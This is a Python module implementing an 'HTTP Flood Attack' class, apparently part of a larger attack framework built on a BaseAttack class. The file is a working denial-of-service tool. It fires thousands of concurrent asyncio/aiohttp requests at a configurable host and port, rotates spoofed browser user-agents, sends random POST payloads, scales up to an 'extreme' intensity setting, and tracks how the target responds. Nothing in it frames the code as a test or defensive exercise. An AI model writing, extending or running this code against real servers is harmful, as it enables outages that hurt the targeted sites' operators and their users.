#!/usr/bin/env python3
"""
HTTP Flood Attack Module
Sends multiple HTTP requests to overwhelm the target server
"""

import time
import random
import string
import aiohttp
import asyncio
from typing import Dict, Any
from .base_attack import BaseAttack

class HTTPFloodAttack(BaseAttack):
    """HTTP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.session = None
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15',
            'Mozilla/5.0 (Android 11; Mobile; rv:68.0) Gecko/68.0 Firefox/88.0'
        ]
    
    def get_name(self) -> str:
        return "HTTP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends multiple HTTP requests to overwhelm the target server with traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'attack_intensity': {
                'type': 'select',
                'default': 'medium',
                'options': ['low', 'medium', 'high', 'extreme'],
                'description': 'Attack intensity level (affects request count and concurrency)'
            },
            'duration': {
                'type': 'int',
                'default': 60,
                'min': 10,
                'max': 3600,
                'description': 'Attack duration in seconds (0 = until manual stop)'
            },
            'request_count': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 50000,
                'description': 'Number of requests to send'
            },
            'concurrent_requests': {
                'type': 'int',
                'default': 50,
                'min': 10,
                'max': 500,
                'description': 'Number of concurrent requests'
            },
            'request_delay': {
                'type': 'float',
                'default': 0.01,
                'min': 0.001,
                'max': 5.0,
                'description': 'Delay between requests (seconds)'
            },
            'method': {
                'type': 'select',
                'options': ['GET', 'POST', 'HEAD'],
                'default': 'GET',
                'description': 'HTTP method to use'
            },
            'payload_size': {
                'type': 'int',
                'default': 1024,
                'min': 100,
                'max': 10000,
                'description': 'Size of POST payload in bytes'
            }
        }
    
    def _apply_intensity_settings(self, intensity: str, base_count: int, base_concurrent: int, base_delay: float):
        """Apply intensity multipliers to attack parameters"""
        intensity_settings = {
            'low': {'count_multiplier': 0.5, 'concurrent_multiplier': 0.5, 'delay_multiplier': 2.0},
            'medium': {'count_multiplier': 1.0, 'concurrent_multiplier': 1.0, 'delay_multiplier': 1.0},
            'high': {'count_multiplier': 2.0, 'concurrent_multiplier': 2.0, 'delay_multiplier': 0.5},
            'extreme': {'count_multiplier': 5.0, 'concurrent_multiplier': 3.0, 'delay_multiplier': 0.1}
        }
        
        settings = intensity_settings.get(intensity, intensity_settings['medium'])
        
        adjusted_count = int(base_count * settings['count_multiplier'])
        adjusted_concurrent = int(base_concurrent * settings['concurrent_multiplier'])
        adjusted_delay = base_delay * settings['delay_multiplier']
        
        return adjusted_count, adjusted_concurrent, adjusted_delay
    
    def _execute_attack(self) -> None:
        """Execute HTTP flood attack"""
        try:
            # Apply intensity settings
            intensity = self.params.get('attack_intensity', 'medium')
            request_count, concurrent_requests, request_delay = self._apply_intensity_settings(
                intensity,
                self.params.get('request_count', 1000),
                self.params.get('concurrent_requests', 50),
                self.params.get('request_delay', 0.01)
            )
            
            # Get other parameters
            method = self.params.get('method', 'GET')
            payload_size = self.params.get('payload_size', 1024)
            duration = self.params.get('duration', 0)
            
            # Set attack as running
            self.is_running = True
            self.stats['start_time'] = time.time()
            
            # Create async event loop
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            
            # Run the attack
            loop.run_until_complete(
                self._run_http_flood(
                    request_count,
                    concurrent_requests,
                    request_delay,
                    method,
                    payload_size
                )
            )
            
            loop.close()
            
        except Exception as e:
            self._add_error(f"HTTP flood execution error: {str(e)}")
        finally:
            # Mark as completed
            self.is_running = False
            self.stats['end_time'] = time.time()
    
    async def _run_http_flood(self, request_count: int, concurrent_requests: int, 
                             request_delay: float, method: str, payload_size: int):
        """Run HTTP flood attack asynchronously"""
        try:
            # Create session
            timeout = aiohttp.ClientTimeout(total=10)
            async with aiohttp.ClientSession(timeout=timeout) as session:
                self.session = session
                
                # Create semaphore to limit concurrent requests
                semaphore = asyncio.Semaphore(concurrent_requests)
                
                # Create tasks
                tasks = []
                for i in range(request_count):
                    if not self.is_running:
                        break
                    
                    task = asyncio.create_task(
                        self._send_request(semaphore, method, payload_size)
                    )
                    tasks.append(task)
                    
                    # Add delay between task creation
                    if request_delay > 0:
                        await asyncio.sleep(request_delay)
                
                # Wait for all tasks to complete
                if tasks:
                    await asyncio.gather(*tasks, return_exceptions=True)
                    
        except Exception as e:
            self._add_error(f"HTTP flood async error: {str(e)}")
    
    async def _send_request(self, semaphore: asyncio.Semaphore, method: str, payload_size: int):
        """Send individual HTTP request"""
        async with semaphore:
            try:
                if not self.is_running:
                    return
                
                # Prepare headers
                headers = {
                    'User-Agent': random.choice(self.user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                }
                
                # Prepare URL
                protocol = 'https' if self.target.get('use_ssl', False) else 'http'
                url = f"{protocol}://{self.target['host']}:{self.target['port']}"
                
                # Add path if specified
                if self.target.get('path'):
                    url += self.target['path']
                
                # Prepare payload for POST requests
                data = None
                if method == 'POST' and payload_size > 0:
                    data = self._generate_payload(payload_size)
                
                # Send request
                start_time = time.time()
                
                if method == 'GET':
                    async with self.session.get(url, headers=headers) as response:
                        await self._handle_response(response, start_time)
                elif method == 'POST':
                    async with self.session.post(url, headers=headers, data=data) as response:
                        await self._handle_response(response, start_time)
                elif method == 'HEAD':
                    async with self.session.head(url, headers=headers) as response:
                        await self._handle_response(response, start_time)
                
                # Update detailed statistics
                request_size = len(str(headers)) + (len(data) if data else 0)
                self._update_stats(packets=1, bytes=request_size)
                self.stats['requests_sent'] += 1
                
            except Exception as e:
                self._add_error(f"Request error: {str(e)}")
    
    async def _handle_response(self, response, start_time: float):
        """Handle HTTP response with detailed statistics"""
        try:
            response_time = (time.time() - start_time) * 1000  # Convert to milliseconds
            
            # Record response time
            self.stats['response_times'].append(response_time)
            
            # Track status codes
            status_code = str(response.status)
            if status_code in self.stats['status_codes']:
                self.stats['status_codes'][status_code] += 1
            else:
                self.stats['status_codes'][status_code] = 1
            
            # Log response details
            if response.status < 400:
                # Successful response
                self.stats['successful_requests'] += 1
                
                # Store response info for debugging
                response_info = {
                    'status': response.status,
                    'response_time': response_time,
                    'content_length': response.headers.get('content-length', 'unknown'),
                    'server': response.headers.get('server', 'unknown'),
                    'timestamp': time.time()
                }
                
                # Keep only last 100 responses to avoid memory issues
                if len(self.stats['target_responses']) >= 100:
                    self.stats['target_responses'].pop(0)
                self.stats['target_responses'].append(response_info)
                
            else:
                # Error response
                self.stats['failed_requests'] += 1
                self._add_error(f"HTTP {response.status}: {response.reason} (Response time: {response_time:.2f}ms)")
                
        except Exception as e:
            self.stats['failed_requests'] += 1
            self._add_error(f"Response handling error: {str(e)}")
    
    def _generate_payload(self, size: int) -> str:
        """Generate random payload data"""
        chars = string.ascii_letters + string.digits + string.punctuation
        return ''.join(random.choice(chars) for _ in range(size))
    
    def stop(self) -> None:
        """Stop the attack and cleanup"""
        super().stop()
        
        # Close session if exists
        if self.session:
            try:
                if not self.session.closed:
                    asyncio.create_task(self.session.close())
            except:
                pass
